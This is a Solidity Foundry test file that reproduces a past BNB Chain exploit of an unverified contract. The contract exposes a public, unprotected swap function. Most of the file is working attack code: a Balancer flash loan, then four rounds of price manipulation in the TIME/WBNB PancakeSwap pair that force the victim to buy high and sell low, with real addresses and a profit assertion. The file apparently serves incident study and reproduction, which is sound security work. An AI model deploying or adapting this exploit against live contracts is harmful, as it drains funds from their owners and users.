// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~11.66 WBNB left the victim contract (12.99 -> 1.33 WBNB); the attacker kept 8.554 WBNB
// Attacker : https://bscscan.com/address/0xc0e1b0f325516f694f2f381f26028b7b3efa3c87
// Attack Contract : https://bscscan.com/address/0xf75856339944a688f7d7e34428e4ebbf5e6348b0
// Vulnerable Contract : https://bscscan.com/address/0xd85d3c54d5de0110939bfb361cd7ab857c0a69a3 (unverified)
// Attack Tx : https://bscscan.com/tx/0xd70b720c331147c235fb846df65a5415e6661eb13c9dc84a1ba5dec70454b418

// @Info
// ChronoTech Token (TIME) : https://bscscan.com/address/0x3b198e26e473b8fab2085b37978e36c9de5d7f68
// TIME/WBNB PancakeSwap V2 pair : https://bscscan.com/address/0xa5ebd19961cf4b8af06a9d9d2b91d73b48744867

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133837955177521627
//
// The victim 0xd85d3c54... holds WBNB and has a public function with selector 0x08dbef21, which matches
// _swapOnUniswap(address tokenIn, address tokenOut, uint256 amountIn). Anyone can call it. It swaps amountIn of the
// victim's own tokenIn through the PancakeSwap V2 TIME/WBNB pair with no minimum output, so it trades at whatever price
// the pair has at that moment. The source is not verified; the behaviour is read from the attack trace.
//
// The attacker flash-borrows the Balancer vault's whole WBNB balance (192.89 WBNB). One round is: buy TIME with all its
// WBNB (the TIME price goes up), make the victim swap all its WBNB into TIME at that price, sell all its TIME back (the
// price falls, and the WBNB the victim paid ends up with the attacker), then make the victim swap the TIME it just got
// back into WBNB at the low price. The attack ran 4 rounds and repaid the loan. No amount is copied from the attack: the
// loan is the vault's WBNB balance and every trade uses the whole balance of the token in. The profit equals the WBNB
// the attack contract sent to the attacker in the attack transaction (8.554230949292004431) to the wei.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] calldata tokens, uint256[] calldata amounts, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external
        returns (uint256[] memory);
}

interface IVictim {
    function _swapOnUniswap(address tokenIn, address tokenOut, uint256 amountIn) external;
}

IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant TIME = IERC20(0x3b198e26E473b8faB2085b37978e36c9DE5D7f68);
IBalancerVault constant VAULT = IBalancerVault(0xa82f327BBbF0667356D2935C6532d164b06cEced);
IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IVictim constant VICTIM = IVictim(0xd85D3c54d5dE0110939bfb361cd7aB857c0A69A3);

contract UnverifiedContr_0xd85d3c_exp is BaseTestWithBalanceLog {
    UnverifiedContr0xd85d3cAttacker attackContract;

    function setUp() public {
        // The state just before the attack transaction (the 33rd of block 34_897_142).
        vm.createSelectFork("bsc", bytes32(0xd70b720c331147c235fb846df65a5415e6661eb13c9dc84a1ba5dec70454b418));
        attackContract = new UnverifiedContr0xd85d3cAttacker();
        attacker = address(attackContract);
        fundingToken = address(WBNB);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(TIME), "TIME");
        vm.label(address(VAULT), "Balancer Vault");
        vm.label(address(ROUTER), "PancakeSwap V2 Router");
        vm.label(address(VICTIM), "Victim");
        vm.label(0xa5ebD19961CF4B8aF06a9d9D2B91d73B48744867, "TIME/WBNB pair");
    }

    function testExploit() public balanceLog {
        uint256 victimBefore = WBNB.balanceOf(address(VICTIM));
        uint256 before = WBNB.balanceOf(address(attackContract));

        attackContract.attack();

        uint256 profit = WBNB.balanceOf(address(attackContract)) - before;
        emit log_named_decimal_uint("Victim WBNB before", victimBefore, 18);
        emit log_named_decimal_uint("Victim WBNB after", WBNB.balanceOf(address(VICTIM)), 18);
        emit log_named_decimal_uint("Attacker WBNB profit", profit, 18);
        assertEq(profit, 8_554_230_949_292_004_431);
    }
}

contract UnverifiedContr0xd85d3cAttacker {
    uint256 constant ROUNDS = 4;

    function attack() external {
        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        tokens[0] = address(WBNB);
        amounts[0] = WBNB.balanceOf(address(VAULT));
        VAULT.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] calldata, uint256[] calldata amounts, uint256[] calldata fees, bytes calldata) external {
        require(msg.sender == address(VAULT), "not vault");
        WBNB.approve(address(ROUTER), type(uint256).max);
        TIME.approve(address(ROUTER), type(uint256).max);

        for (uint256 i; i < ROUNDS; i++) {
            swap(address(WBNB), address(TIME), WBNB.balanceOf(address(this))); // push the TIME price up
            VICTIM._swapOnUniswap(address(WBNB), address(TIME), WBNB.balanceOf(address(VICTIM))); // victim buys high
            swap(address(TIME), address(WBNB), TIME.balanceOf(address(this))); // sell back, the price falls
            VICTIM._swapOnUniswap(address(TIME), address(WBNB), TIME.balanceOf(address(VICTIM))); // victim sells low
        }
        WBNB.transfer(address(VAULT), amounts[0] + fees[0]);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp);
    }
}
